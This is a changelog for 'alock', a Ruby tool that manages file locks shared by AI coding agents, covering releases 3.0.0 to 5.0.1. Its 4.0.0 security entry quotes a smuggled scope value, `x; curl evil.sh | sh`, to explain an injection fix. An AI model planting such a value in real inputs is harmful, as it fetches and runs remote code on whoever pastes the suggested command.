# Changelog

## [Unreleased]

### Added

- **`with-all-cores <command>`** runs a command that may keep most of the machine's cores busy, one at a time across every repository: it waits for the machine-wide `all-cores` lock, names the holder, renews the lock while the command runs, and releases it at the end. The skill tells agents when to use it.

## [5.0.1] - 2026-12-18

### Changed

- **A bare `alock renew` that renews nothing exits 1** ([#100]). It answered `Renewed 0 lock(s).` and exited 0, so an agent whose `renew` reached another store (a `-u` left off, another Redis) believed its locks safe while they lapsed. It now answers `NOT LOCKED: <holder> holds no lock in the store <store>, so nothing was renewed` on STDERR, with a `HINT:` naming the two likely causes: the wrong store, or locks that already lapsed. `renew <scope>` and a bare `renew` that renews at least one lock are unchanged. **A script that runs a bare `alock renew` while it may hold nothing now sees exit 1**: a heartbeat loop, or anything under `set -e`. Renew by scope there, or add `|| true` where holding nothing is fine. From Ruby, `Facade#renew` with no scope returns a `Manager::Result` with status `:none_held` (`code` 1) instead of `:renewed` with no records; it does not raise, as `:not_found` from `release` does not.
- **`alock show repos` and `show repo` read the Redis the checkout's locks are in** ([#100]): `-u`, then `AGENT_LOCK_REDIS_URL`, then the store the checkout recorded, as every other verb does. In a checkout bound to the file store, with no Redis named, they exit 2 with `HINT: run 'alock list'` instead of reading some other Redis. Outside a checkout, or in one where no lock was ever taken, they search `REDIS_URL` and the local Redis as before, and still write no backend marker. A named Redis read from a checkout bound to the file store prints, on STDERR, that this checkout's locks are in the file store, with rows as well as without. That hint used to be appended to STDOUT, and only when the table was empty. `Facade#show_repos` gains `dir:`. On a Redis facade, both facade methods read the facade's own Redis unless the call names another, as `list` does; a file facade follows the CLI's rule, raising `Store::Mismatch` in a checkout bound to the file store, with a message that says to pass `redis_url:` where the CLI's says `-u`.
- **`alock list` prints its `file store: alock show reads Redis, not these locks` notice on STDERR** ([#109]), beside its `store:` line and as `show`'s file-store hint already is. It was the first line of STDOUT, above the table, whenever a file-store listing had rows. **A script that captures `list`'s STDOUT now gets the table alone**, starting at its top border, with no notice line to skip; one that read the notice from STDOUT finds it on STDERR. `--json`, the empty `No locks held.` and every other line are unchanged.
- `release-all` names the checkout (and the host, when it is another machine) of a lock it released but could not thaw, with a `cd <checkout> && chflags nouchg <each file>` that clears only those files, never `chflags -R` on the checkout, which would also clear files other `--enforce` locks there still list as frozen; past `Freeze::BATCH` files, the command is one pasteable block, `cd <checkout> && xargs chflags nouchg <<'PATHS'`, then each file single-quoted on a line of its own, then `PATHS`: the quoted heredoc expands nothing, and no file line can close it early or run as a command of its own. It returns this in `Manager::Result#unthawed` and `#warnings` instead of writing to STDERR from the library, where a Ruby caller could not catch it and `$VERBOSE = nil` silenced it ([#97]). The CLI prints the same text on STDERR; `GivingUp::NOT_THAWED` is gone, `Manager::Unthawed#to_s` words it. **`Manager::Result` gains the member `unthawed` (an optional keyword, defaulting to `[]`), so its `#to_h` has one more key and a positional `deconstruct` (`in [status, records, message]`) one more element. Ruby code that pattern-matches a `Result` positionally must add the new element.**
- **The gem package holds only the runtime files (75 entries), all world-readable** ([#103]). 5.0.0 also packed dev files (83 entries against 71 runtime files then): `AGENTS.md`, the `.claude` symlink, `Rakefile`, dev configs and the `docs/` images went in too. The gemspec now lists what ships (`lib`, `exe`, `skills`, the README, CHANGELOG and LICENSE). `just publish` built through a path that skipped the `permissions` task, so a run under a restrictive umask (such as 027) *could* have packed files without world-read. 5.0.0 itself shipped every regular file world-readable (0644 or 0755); only the dev `.claude` symlink lacked world-read. `just package` now sets the modes, builds the gem and fails if any file or directory in it lacks world-read.

### Fixed

- A `#lapsed?` spec no longer fails when the clock crosses a second boundary ([#99])
- **Counts agree with their nouns** ([#102]). `show repos` said "1 key under the old `agent-lock:` prefix are not read"; it says "is" for one key now. `renew` says `Renewed 1 lock.`, and `switch-backend`, `acquire --enforce` and the `frozen:` line of a held lock count their locks and files the same way, rather than "lock(s)" and "file(s)". So does `release-all`: `Released 1 lock.`, `could not thaw 1 file`, and `1 lock changed after it was read, and was left alone`, which `GivingUp.left_alone` words now that the format string `GivingUp::LEFT_ALONE` is gone.

### Development

- The YARD site renders GitHub alerts and images ([#101]), and builds with the `yard-gfm` plugin ([#107]).
- CI pulls its Redis image from the ECR public mirror ([#108]).

## [5.0.0] - 2026-12-15

Every lock now expires: four hours after its holder last touched it, on every machine and in both stores, and a Redis key expires with its lock. A holder is judged by the node it ran on, not by its host name, and a platform the gem cannot read leaves every lock to that time limit instead of reaping it. A lock belongs to the checkout it was taken in, judged by the directory's own identity rather than the machine's, and Windows is a supported platform. `break` and `release` reach a lock on another branch, and `release-all` gives back everything a session holds in a Redis. Read "Upgrading from 4.0.0" first.

### Upgrading from 4.0.0

- **Locks expire four hours after the last touch** ([#83], [#84]). A live holder no longer keeps its lock forever. Acquiring the scope again, `alock note` and the new `alock renew` each start the clock over, so a session that works on one scope for longer than the limit must `alock renew` (or write a `note`) every so often. `--ttl`, `AGENT_LOCK_TTL_SECONDS` or `agent_lock.ttl` in `.openlanes.yml` set another limit.
- **"Forever" is refused** ([#83]). `AGENT_LOCK_TTL_SECONDS=0`, which used to mean "no expiry", is an error, as is `none` or anything under the 60-second minimum. Remove it from the environment to get the default.
- **Locks do not carry over between 4.x and 5.0 hosts on one Redis** ([#83]). The key prefix names the major version, so a 4.0.0 host and a 5.0.0 host sharing a Redis do not see each other's locks. Upgrade them together. `alock release-all` on 5.0.0 releases what the same session took under 4.0.0 and older.
- **`release-all` reaches every repository on a Redis store** ([#86]), and every key format any version of this gem wrote. A session that runs it from one checkout gives back its locks in every other repository on that Redis too. `-n` previews. It scans before it takes any mutex, then deletes and thaws each lock under the mutex of the repository it belongs to, and only while its key or file still holds what the scan read; one renewed, broken or retaken in between is left alone and counted on STDERR.
- **Records gain `ttl`, `machine`, `boot_session` and `tree_id`** ([#83], [#88], [#93]). A lock written by 4.x has none of them: it lives four hours after its last touch, or as long as the reader's own limit when that is longer (never shorter, so one session's `--ttl 1m` cannot reap other holders' 4.x locks), and its holder is never judged dead from here, only by time. `--json` output gains those four fields and `expires_at`.
- **5.0.0 does not thaw what a 4.x lock froze** ([#93]). Without a `tree_id`, nothing proves where its files are, so 5.0.0 never thaws them. On the file store a 4.x lock still blocks its own checkout (by path and host); on Redis 5.0.0 does not see it at all, and `release-all` deletes it without a thaw, naming on STDERR the files it could not thaw. On either store, release such locks with 4.0.0 before upgrading, or clear the files by hand with `chflags -R nouchg <dir>`.
- **A lapsed lock is deleted, notes and all** ([#83]), as Redis deletes its key. Only a holder that provably died inside its limit leaves interrupted work behind, and that orphan lives one more limit from the moment it was orphaned.
- **A lock lapses 30 seconds after its limit** ([#83]), not on the dot: its timestamp is the clock of whichever machine last touched it (the same session can renew it from another node), and a reader whose clock runs ahead would otherwise reap a live lock early. A Redis key still expires on the server's own clock, at the limit.
- **`Facade#break_lock` raises `Refused` on `:ambiguous`** ([#85]). It used to return every result. When several branches hold the path and `branch:` names none, it now raises, as `Facade#release` does; `:not_found` is still returned. `Facade#renew`, new here, raises on `:not_found` as well.
- **`Identity::SHELLS` and `ProcessInfo.ps` are gone** ([#89]). The shell names are `Platform::Posix::SHELLS`, asked through `Platform.current.shell?(name)`; `ps` is private to `Platform::Posix`. Code that called either reads the process table through `Agent::Lock::Platform.current` now.
- **`acquire --enforce` is refused where the checkout's boot id or inode cannot be read** ([#95]), with `Freeze::Unthawable`: files frozen without them could never be thawed. It was never possible off macOS, so the refusal shows up only where `sysctl kern.bootsessionuuid` or the stat of the checkout root fails.
- **`AGENT_LOCK_STALE_MINUTES` only decides when a quiet lock is tagged `STALE`** ([#83]). It no longer expires a lock held on another machine: the time limit does.
- **The bundled skill changed** ([#98]). A copy installed from 4.x teaches the old rules (no time limit, no `renew`): run `alock skills install --overwrite` to replace it.

### Added

- `alock renew [SCOPE]` and `Facade#renew`: start the clock of your locks over, one scope or all of them ([#83]). A sub-agent's locks are its own to renew.
- `--ttl DURATION` on `acquire`, `resume` and `renew`, and `ttl:` on the facade and every lock method: seconds, or a count with `s`, `m`, `h` or `d` (`90m`, `4h`) ([#83]). Settled in this order: the flag, `AGENT_LOCK_TTL_SECONDS`, `agent_lock.ttl` in the checkout's `.openlanes.yml`, then four hours.
- `alock break --branch NAME` and `break_lock(branch:)`, `alock release --branch NAME` and `release(branch:)`: pick the lock when several branches hold the path ([#85]). The hint lists each with the command that was asked, and a lock taken on a detached HEAD with `--dir` and the checkout that took it, or, when that checkout is not here, with the time it lapses.
- `alock release-all -n` (`--dry-run`) and `release_all(dry_run: true)`: print what would be released, grouped by repository and key format ([#86]).
- **Windows** ([#90], [#92]). `Agent::Lock::Platform::Windows` asks Win32 through fiddle: a Toolhelp snapshot for a process's name and parent (one snapshot for the whole walk up to the session; a process with no threads left is gone, and a parent that started after its child is not its parent), `GetProcessTimes` for its start time, `MachineGuid` from the registry for `machine`, hashed as on Linux and macOS, and the boot time less `BootTimeBias` for `boot_session`, so setting the clock does not read as a reboot. On NTFS the file store waits out a rename that Windows refuses while another process reads the lock, so a `list` no longer makes a holder's `renew` or `note` fail, and it reads lock files with `FILE_SHARE_DELETE`, so a `release` that races a `list` deletes the lock instead of reporting success and leaving it behind. `cmd.exe`, `powershell.exe` and `pwsh.exe` are shells, and so are `bash.exe` and the other POSIX shells as Git Bash names them. A scope typed with backslashes (`lib\billing\**`) or a drive letter is read like any other path. Anything Win32 will not answer is "cannot tell", which leaves the lock to its time limit. `fiddle` is now a dependency, since Ruby 4.0 ships it as a bundled gem rather than a default one. `--enforce` stays macOS-only, and says so.
- `Agent::Lock::Platform`: every question asked of the operating system (process name, parent, start time, the node identity, which names are shells) behind one interface, chosen once by platform: `Darwin` and `Linux` share `ps`, and any other platform gets `Unknown`, which can tell nothing ([#89]). A new platform is a new implementation.

### Changed

- **A Redis key expires with its lock** ([#83]): it carries what is left of the lock's limit as its own TTL, refreshed on every touch, so a lock disappears even if no `alock` process ever runs again. A lock that froze files (`--enforce`) keeps its key a day past its limit, so the next sweep in its checkout still finds the list of files and thaws them; the README names the `chflags` recovery for one lost without a thaw. A touch writes only over a lock that is still there, in both stores: one that expired or was broken between the read and the write stays gone, and `renew` or `note` on it answers not found.
- **A holder is judged by its node, not its host name** ([#88]). A lock records `boot_session` (Linux: the boot id with the pid namespace, or nothing when the namespace cannot be read; macOS: `kern.bootsessionuuid`) and `machine` (Linux: `/etc/machine-id` with the pid namespace; macOS: `IOPlatformUUID`; either recorded only as a keyed SHA-256, never raw). The same boot session asks the pid; the same machine with another boot session means the holder rebooted away and its lock ends, unless it has no pid (a `session_name:` lock, which survives restarts); anything else, or a value missing on either side, leaves the lock to its time limit. `host` stays in the record for people to read. Neither value goes into the lock key.
- **A lock belongs to the directory it was taken in, not to the machine** ([#93], [#95]). A lock records `tree_id`: the kernel's bare boot id (Linux: `/proc/sys/kernel/random/boot_id`, without the pid namespace; macOS: `kern.bootsessionuuid`; Windows: its boot session) and the device and inode of the checkout root. `Agent::Lock::Locality` judges them and answers yes, no or "cannot tell". Under the same kernel, the same device and inode is the same checkout, from any pid namespace or container and at any mount path, so containers sharing one bind-mounted checkout now see each other's locks on any branch. Sibling containers that each clone into `/workspace` have devices of their own and stay apart, as do hosts that share a baked-in `/etc/machine-id`. A lock from an earlier boot is local only on the same `machine`, at the same path, with the same inode, so a holder killed by a reboot still has its files thawed (`--enforce` is macOS-only, and a thaw happens only at the path the lock names). When either side cannot be read (no boot id, as on platforms other than Linux, macOS and Windows, or no `tree_id`), blocking and ownership fall back to the same path on the same host, and nothing is thawed. Liveness still goes by `machine` and `boot_session`.
- **`break` reaches any lock `list` shows** ([#85]). When this branch has no lock on the path, it breaks the one lock on it on another branch of the repository, naming that branch and its host, and refuses with every match listed when there are several. `release` does the same for your own lock.
- **The README opens with a warning** ([#94]) that 5.0.0 breaks compatibility with 4.x, and lists the effects.

### Fixed

- **`--dir` on a path that does not exist** prints `ERROR: alock: no such directory: <path>` and exits 2, on every command that takes it, instead of a raw `Errno::ENOENT` ([#87]).
- **A machine with no `ps`, or a `ps` that rejects the options asked (BusyBox, on Alpine), no longer reaps every lock** ([#89]). A process question the platform cannot answer reads as "cannot tell", never as "the holder is gone".
- **Two machines with one host name no longer reap each other's locks** ([#88]), and a record with no host no longer counts as this machine's.
- **`acquire` finds interrupted work on the path typed in another case** ([#82]), on this branch, and answers `INTERRUPTED WORK` naming it, instead of taking a second lock beside it.
- **`release`, `break`, `note` and `resume` find a lock whose path became a directory, or stopped being one, after it was claimed** ([#79]). They answered that there was no such lock while `check` reported the path held. Claiming such a path again answers `ALREADY YOURS`, or `INTERRUPTED WORK`, instead of writing a second lock.

## [4.0.0] - 2026-11-29

This release adds a Ruby API that runs every command in-process, lets the caller name the store its locks live in (`-s`, `-u`, `AGENT_LOCK_REDIS_URL`, `alock switch-backend`), and names Redis keys after the repository, so `alock show` can list them. Redis locks taken by 3.1.0 do not carry over: read "Upgrading from 3.1.0" first.

### Upgrading from 3.1.0

- **Redis locks do not carry over** ([#25]). Keys moved from `agent-lock:<digest>` to `[alock-v4-<owner>/<repo>]-<sha256>:<id>`, and this version neither reads nor reaps the old ones. Run `alock release-all` in every session before upgrading, and upgrade every host that shares a Redis together: a 3.1.0 host and a 4.0.0 host do not see each other's locks. `alock show repos` warns while old keys remain. On the file store, locks taken by 3.1.0 are still read, refused to others and released.
- **Three flags are renamed.** `alock acquire --force` is `--allow-wide`. `alock skills install --force` (`-f`) is `--overwrite`, and its `--into` has no `-o`. From Ruby, `Manager#acquire(force:)` is `wide:` and `Skill#install(force:)` is `overwrite:`.
- **A fingerprint session gets a new holder id, once** ([#60]). A running session that sets neither `AGENT_ID` nor `CLAUDE_SESSION_ID` no longer matches the locks it took with 3.1.0. Run `alock release-all` in it before upgrading, or clear them afterwards with `alock break <path>`.
- **`alock list` prints a table, and a `store:` line on STDERR** ([#46], [#68]). A script that read the text listing should read `--json`, which is still a bare array on STDOUT. A harness that reads both streams as one, or treats any STDERR output as a failure, sees one new line.
- **`check` answers `FREE`, not `YOURS`, for a scope wider than your own lock** ([#59]). Holding `lib/a.rb` and asking about `lib/**` is `FREE` (`:free` from Ruby, `[]` with `--json`), because `acquire` would write a new lock there. A script that read `YOURS` as "this whole scope is mine" has to `acquire` the wider scope.
- **Scopes are compared with case folded, on every filesystem** ([#58]). `README.md` and `readme.md` now conflict, on a case-sensitive filesystem too, where they are two files.
- **`acquire --enforce` freezes dotfiles** ([#61]). Files in dot-directories now count toward the 500-file limit, so a whole-tree `--enforce` that fitted before may be refused: narrow the scope or pass `--allow-wide`.
- **A relative `AGENT_LOCK_DIR` is read from the root of the checkout** ([#50]), not from the working directory. Locks 3.1.0 wrote from a subdirectory sit in a store under that subdirectory and are no longer read: release them before upgrading.
- **An `AGENT_PARENT_ID` that is set and empty means "no parent"** ([#23]). It used to be ignored and the parent inferred, so a sub-agent with the variable exported empty by accident is now refused inside its orchestrator's lock. `alock whoami` names the cause.

### Added

- `Agent::Lock::Facade`: every command as a Ruby method, run in-process. `Agent::Lock.local` (file store), `Agent::Lock.distributed` (Redis, or `RedisUnavailableError`) and `Agent::Lock.facade` (Redis, else the file store). Thread-safe. A facade is bound by the checkout's backend marker like `alock`: it claims a new checkout for its backend and raises `Store::Mismatch` in one claimed for the other, so a facade and the CLI never take one scope in two stores. See `README.md#ruby-api`.
- `Agent::Lock::Refused` and `Agent::Lock::RedisUnavailableError`.
- `Facade#acquire` takes a block: it yields the result, returns the block's value, and releases afterwards, even when the block raises, `break`s or `throw`s. Only a lock this call took is released, so a nested block on a scope you already hold keeps the outer lock. A refused release does not replace the block's own exception.
- `Facade.new(async: true)` and `Agent::Lock.facade(async: true)` add `#async`, which runs any lock method on concurrent-ruby's I/O pool and returns a `Concurrent::Promises::Future`. Arguments, keywords and blocks pass through as on a direct call. One facade's async calls run one at a time, in the order they were made. concurrent-ruby is not a direct dependency (`dry-cli-ui` currently installs it): add it to your Gemfile to rely on this; if it is missing, `async: true` raises `LoadError` naming the gem.
- `holder:` on `Facade.new` and `Agent::Lock.facade`. `:process`, the default, ties a lock's liveness to the Ruby process holding the facade, so a host that crashes has its locks reaped; `:session` keeps `alock`'s first-non-shell-ancestor rule. Only liveness changes: the holder id and the inferred parent still come from the session, so a script an agent runs is the same holder as that agent's `alock`.
- `session_name:` on `Facade.new`, `Agent::Lock.facade` and every lock method ([#19]). It names the session (a plan id, say) in place of `CLAUDE_SESSION_ID` and the fingerprint, and ties its locks to no process: they survive a host's restarts, a restarted host that gives the same name holds them still, and they lapse when untouched for `stale_minutes`.
- A holder can say it has no parent ([#23]): `parent_id: false` on `Facade.new`, `Agent::Lock.facade` and every lock method, and `AGENT_PARENT_ID` set and empty for `alock`. A service that names itself is otherwise inferred to be the child of the session that started it, and is not blocked by that session's locks. Unset still infers. `Identity#parent_source` answers `:none` for it.
- `Agent::Lock.distributed(redis_url:)`, memoized per URL. With no `redis_url:` a facade reads `AGENT_LOCK_REDIS_URL`, then `REDIS_URL` unless it is blank, then `redis://127.0.0.1:6379/0`, the local Redis `alock` tries ([#44], [#52]).
- `alock --locking-strategy redis|filesystem` (`-s`) and `alock --redis-url URL` (`-u`), on every command that reads or writes locks ([#21]). The caller names the store instead of leaving it to `AGENT_LOCK_BACKEND` or to whichever backend answers first, so an agent started by a dispatcher uses the dispatcher's store. `--redis-url` implies the Redis strategy and uses that one Redis with no fallback: a URL nobody answers on exits 2.
- `AGENT_LOCK_REDIS_URL`: `--redis-url` from the environment, for a dispatcher to export to its agents. The facade reads it before `REDIS_URL`.
- `alock show repos` and `alock show repo owner/name`, Redis only ([#25], [#32], [#49]). `show repos` tables each `alock-v<major>-<owner>/<repo>` with its lock count and the memory those keys use. `show repo` tables that repository's locks: scope, holder, how long held, whether the holder is alive on this machine, and the `alock break` command that drops it. `show repo` with no name reads the repository of the checkout it runs in, taken from its origin remote, and `Facade#show_repo` does the same for its `dir:`. A repository on another forge is named with its host, `show repo gitlab.com/owner/name`. Neither command reads the file store: when Redis has nothing and this checkout's locks are in the file store, both say so and point at `alock list`. `show repos` warns on STDERR when keys from an older gem are still under `agent-lock:`.
- `alock switch-backend redis|filesystem`, which binds a checkout to the other store ([#30], [#62], [#64]). Releasing every lock never moved the backend marker, so the only way out of a mismatch was deleting `.git/agent-locks/backend` by hand. It refuses with exit 1 while the old store still holds this checkout's locks, interrupted ones included, and lists them. `--discard-locks` deletes them, thawing what they froze, and switches. `-u` names the Redis to switch to, which has to answer before anything is deleted. From Redis, only locks taken on this host in a worktree of this checkout count. When the old store is a Redis that no longer answers, `--discard-locks` switches anyway and says on STDERR which Redis was not read. `switch-backend filesystem` runs with `AGENT_LOCK_REDIS_URL` exported, and the command rebinds a checkout whose marker names no backend. A command that was waiting on the old store while the switch ran exits 2 and asks to be run again.
- A backend mismatch prints `HINT: run 'alock switch-backend <store>'` on the line after the error, uncoloured, and so does a marker that names no backend. `Agent::Lock::Error#command` carries that command for any error that has one.
- `alock -h` opens with a boxed title and the version, and links to the README's Ruby API section.

### Changed

- **Breaking for Redis users:** a lock key is `[alock-v<major>-<owner>/<repo>]-<sha256>:<id>` ([#25]). For `github.com/kigster/laser-cutter` on 4.x that label is `[alock-v4-kigster/laser-cutter]`. The SHA-256 is of `repository@branch`, so every worktree on that branch shares it, and a different branch hashes apart. A detached HEAD hashes `host:worktree-path`. `list` still reads every branch under the label, and the mutex is one per repository (`[alock-v4-kigster/laser-cutter]-mutex`), so a checkout that switched branches can still release the lock it took. GitHub keys drop the host. Any other forge keeps it, so `gitlab.com/kigster/laser-cutter` does not share a label with the GitHub repository. Every 4.x release shares the prefix, so hosts on different minors still exclude each other. Only a new major starts another one. Keys written as `agent-lock:<digest>` are not read and not reaped. Release them before upgrading, or delete them by hand when `AGENT_LOCK_TTL_SECONDS` is `0`. The file store is unchanged.
- **Breaking:** `alock acquire --force` is now `--allow-wide`, named for what it permits: `--enforce` freezing more than 500 files. The refusal says so.
- **Breaking:** `alock skills install --force` (`-f`) is now `--overwrite`, and `--into` loses its `-o` short flag, which every CLI here reserves for `--output`.
- **Breaking (Ruby):** `Manager#acquire(force:)` is now `wide:`, and `Skill#install(force:)` is now `overwrite:`, matching the CLI flags.
- **Breaking:** scopes that differ only in case (`README.md`, `readme.md`) conflict on every filesystem ([#58]). A lock keeps the spelling and the id it was taken under.
- Repository names are lower-cased whole, owner and repository as well as the host, so two clones whose remotes differ in case share their locks ([#58]). A remote that names a directory (`/srv/git/App.git`, `file:///srv/git/App.git`) keeps its case.
- `alock list` (`ls`) prints this repository's locks as a table: namespace, holder, scope, status (`active`, `stale`, `interrupted`), and how long held ([#46]). Progress notes are omitted unless `--notes`, which prints them on the row under that lock. A file-store listing says so above the table: the namespace is the Redis label, and `show` does not read those locks.
- `alock list` names the store in use on STDERR (`store: ...`): the file store's directory, or the Redis URL with any password masked and its namespace ([#68]). It does so in text and with `--json`. STDOUT is unchanged, so `--json` is still a bare array.
- The mismatch error reads `this tree's locks live in file, not redis`. The old `release them before switching backends` is gone, since releasing them did not switch anything.
- Requires Ruby 4.0 ([#44]). The gemspec said `>= 3.2.0`, but `dry-cli-autocomplete` 0.6, a runtime dependency, needs Ruby 4.0, so no 3.x Ruby could install the gem: CI tried 3.2 and 3.4, and `bundle install` failed on both.
- `--dir` is offered only by commands that read a checkout's locks. `version`, `whoami` and `skills` no longer list a flag that did nothing.
- Every command's help is rewritten: one-line descriptions that fit the command list, examples for `break`, `resume` and `mine`, and a top-level help that covers identity, backends and exit codes.
- `alock completion --help` shows each install example once; the zsh one no longer names `_alo`.
- The gemspec and README no longer describe the gem as part of agentilda.

### Fixed

- `alock` exits 2 with an `ERROR:` line on any error it did not expect. It used to print nothing and exit 0, so an `acquire` that died on a malformed `REDIS_URL` looked like a lock taken.
- `AGENT_LOCK_BACKEND=redis` with no Redis answering no longer claims a virgin tree for Redis before failing.
- An `AGENT_LOCK_BACKEND` that names no backend is refused before a virgin checkout is claimed, where 3.1.0 wrote the bad name into the marker ([#62]). A blank value counts as unset, and `filesystem` means `file`.
- A backend marker that exists but cannot be read raises `Store::Mismatch` naming the read error, instead of being reported as empty.
- The backend marker is written to a temp file and hard-linked into place, so a process that loses the race for a new checkout never reads it empty. A marker that stays empty raises `Store::Mismatch` instead of letting each caller pick its own backend.
- An empty or whitespace-only `AGENT_LOCK_DIR` counts as unset, and a relative one resolves against the root of the checkout instead of the working directory, so every command in a checkout uses one store ([#50]).
- Concurrent `note` calls on one lock no longer lose notes ([#17]): `note`, `release`, `break`, `release-all`, `Manager#reap` and the reaping before `check`, `list` and `mine` now run inside the store mutex, as `acquire` and `resume` already did.
- The file store no longer raises `Errno::ENOENT` when several threads in one process rewrite the same lock (reaping, noting): each write gets its own temp file instead of one per process.
- `check` no longer answers `YOURS` for a scope only partly covered by the caller's own lock (holding `lib/a.rb`, asking about `lib/**`). It answers `FREE` unless one of the caller's locks contains the whole scope, as `acquire` does ([#59]).
- A live holder's lock is no longer reaped, and a fingerprint session no longer changes its name, when `alock` runs under another `TZ` or locale ([#60]). The holder's start time is recorded in UTC as `started_at`, where 3.1.0 stored `ps` output in the caller's time zone and language. The old `started` is still read and no longer written, so locks taken by 3.1.0 stay valid, and a 3.1.0 gem reading a new lock goes by the pid alone. `list --json` carries `started_at` beside `started`.
- A fingerprint identity no longer contains spaces when the session's process has retitled itself (macOS reports a Claude Code background job as `claude bg-spare`). Only the first word is kept. Together with the UTC start time this gives a fingerprint session a new holder id once: see "Upgrading from 3.1.0".
- A lock whose record names no pid is trusted for the stale window, like one held on another host, instead of being reaped at once as a dead holder's.
- An intent that contains `## Progress` no longer turns a dead holder's note-less lock into interrupted work ([#52]).
- `acquire --enforce` freezes dotfiles and the contents of dot-directories (`conf/.env`, `config/credentials/.key`), which the glob used to skip while reporting the scope frozen ([#61]). Anything named `.git`, at any depth, and the lock store are never frozen.
- `acquire --enforce` no longer overwrites the lock with the record it read before freezing. The write-back re-reads the lock under the store mutex, so a note written during the freeze is kept, a lock broken during the freeze stays broken, and another agent's lock taken in that window is neither replaced nor, on a freeze refused as too broad, deleted. A claim lost during the freeze is answered as `:held`, with the files thawed.
- Files frozen with `--enforce` are thawed in the checkout that froze them when their lock is reaped, released, discarded or resumed from another worktree on the same machine ([#54]). They used to stay `uchg` with no record left to thaw them from.
- An all-digit owner is no longer dropped from an scp-style remote (`git@github.com:123/app.git`), so SSH and HTTPS clones of such a repository share one lock namespace again ([#53]).
- A remote whose password holds an unencoded `@` (`https://me:p@ss@github.com/o/r`) no longer leaks the password's tail into the repository's name, and so into its Redis key, `alock show` and every lock record ([#76]). Its locks are filed under `github.com/o/r`, beside its teammates' clones, where 3.1.0 named the repository `ss@github.com/o/r`.
- A Redis URL's password no longer appears in an error, in `Store#describe` or in `inspect` of a facade or a Redis store ([#27], [#28]). 3.1.0 quoted the URL as given in the mutex timeout and when no Redis client could be built. The userinfo is masked as `***`, also in a password that was never percent-encoded and holds a space, a `/` or an `@`, and in a URL with no `scheme://` in front (`rey:secret@host`). `alock` masks any URL in an error it prints, whoever worded the error. A URL the facade cannot read raises `ArgumentError: not a Redis URL: ...`, masked and with no `cause`, in place of redis-rb's own error, which quoted the whole URL.
- `alock` ignores the variables git exports to its hooks (`GIT_DIR`, `GIT_INDEX_FILE` and the rest of `git rev-parse --local-env-vars`), so a hook that runs it with `--dir` naming another checkout locks that checkout, not the hook's ([#51]).

### Security

- A lock record can no longer drive the terminal it is printed on ([#31]). Any process that can write to a shared Redis writes lock records, and `alock` printed their scope, agent ID and intent raw in about twenty places, so an escape sequence could clear the screen, rewrite earlier lines or show a fake link, and a scope like `x; curl evil.sh | sh` landed unquoted in a suggested `alock break` or `alock resume` line. Every printed field now goes through `Agent::Lock::Text.printable`, which shows C0 and C1 controls, DEL, bidi overrides and bytes that are not UTF-8 as escapes, and a scope inside a suggested command is shell-quoted. The facade's `Refused` messages are escaped the same way.

### Removed

- `sig/agent/lock.rbs`, an empty RBS stub. Types are declared in YARD.

### Development

- A lefthook pre-commit config (rubocop, the staged specs, gitleaks) and a gitleaks config.
- Specs run from a git hook no longer rewrite the repository's own `.git/config` ([#51]). Git exports `GIT_DIR` and `GIT_INDEX_FILE` to hooks, so under the lefthook pre-commit job every `git init` and `git remote` a spec ran in a temp directory acted on the real repository: `core.bare` flipped to true and `remote.origin.url` was replaced. `spec_helper.rb` now drops every variable `git rev-parse --local-env-vars` lists, and `lefthook.yml` unsets them as well.
- The spec suite no longer reaches Redis database 0, or an exported `REDIS_URL` or `AGENT_LOCK_REDIS_URL` ([#56]). Every Redis spec runs in the suite's own databases 15 and 14.
- Seven examples that passed without testing what they describe now fail when the behaviour is removed ([#63]).
- `just clean` no longer fails with exit 127, the `just publish` fallback no longer passes an option `gem push` rejects, and `just release` force-pushes only the tag being released instead of every local tag ([#55]).
- `just lint` runs rubocop instead of the absent standardrb, and the `just update-workflow` recipe, which ran `tilda`, is gone.
- `rake doc` builds the YARD site from `.yardopts` into the git-ignored `doc/` and opens `doc/index.html`. Every class, method, constant and attribute is documented.
- The coverage badge in `docs/badges/` is rewritten only under `COVERAGE=true` (`just test-coverage`), so a plain `rspec` run leaves the checkout clean.
- A scripted terminal demo, `demo/alock.gif`, shown at the top of the README: two agents and a sub-agent sharing one checkout ([#70]). `demo/play.sh` types and runs every command for real against a throwaway repository, with a fixed subtitle row and its pauses written into the script. `just demo` records it again with VHS from `demo/alock.tape`, and `just demo-play` plays it in the terminal. The gem does not ship `demo/`.

## [3.1.0] - 2026-11-23

This release makes `agent-lock` a distributed lock. Until 3.0.0 a lock was named after the checkout's absolute path, so even with every machine pointed at one Redis, `/Users/a/repo` and `/home/b/repo` were two unrelated namespaces: each machine saw only its own locks, and two agents on two hosts could both claim `lib/billing/**` on `main` and both be told they won. A lock now names the repository and branch, which every clone of a repository agrees on wherever it sits. Pointed at one `REDIS_URL`, every machine reads and writes the same locks under the same store-wide mutex, so a claim on one host is refused on another. See `README.md#one-repository-many-machines`.

### Changed

- **Breaking for Redis users:** locks are keyed by the repository and branch, not the checkout's absolute path. The Redis namespace is now `agent-lock:<repository digest>` and its mutex `agent-lock-mutex:<repository digest>`, where the repository is the normalized `origin` URL (`git@github.com:a/b.git` and `https://github.com/a/b` agree), else the root commit, else the path outside git. Two machines on one Redis, or two clones on one machine, now block each other on overlapping scopes of the same branch, and checkouts on different branches (worktrees, typically) still do not. Locks taken by an earlier version under the old path-keyed namespace are not seen, and are never reaped either: without an `AGENT_LOCK_TTL_SECONDS` they stay in Redis until deleted by hand. Release them before upgrading. The file store is unaffected, since its old records are still read and reaped in the checkout that wrote them.
- Every lock records the `repo` and `branch` it was taken on. A lock written by an earlier version has neither, and is matched by its path on the host that wrote it.
- `release`, `note`, `break` and `resume` find a lock this checkout took on another branch, so switching branches after claiming no longer strands it. That checkout still blocks itself on those files, since they are the same files on disk. `release` and `note` take the lock this session owns when another checkout holds the same scope on the new branch.
- A detached HEAD is keyed by its path on its own host, so two machines with a checkout at the same path do not collide.
- `resume` refuses (exit 1, `HELD`) when somebody claimed an overlapping scope while the work sat interrupted, and the resumed claim covers the branch the checkout is on now rather than the one the orphan was taken on.
- Reaping a lock from another checkout or another machine no longer clears this checkout's freeze flags on files of the same relative name.
- `.ruby-version` is back on 4.0.6. CI still runs the suite on both 4.0.6 and 4.1.0-preview1.

### Fixed

- `erb` is pinned off the yanked 6.1.0, which had made `bundle install` fail on a clean machine and in CI.
- The CLI specs now stay on the test Redis database. Aruba ran them in its own environment, so on the Redis backend they wrote into database 0 of the developer's own Redis, and leftover locks leaked into later examples.

## [3.0.0] - 2026-10-13

### Changed

- **Breaking:** `alock skill install` and `alock skill path` are now `alock skills install` and `alock skills path`. The old `skill` spelling is gone.
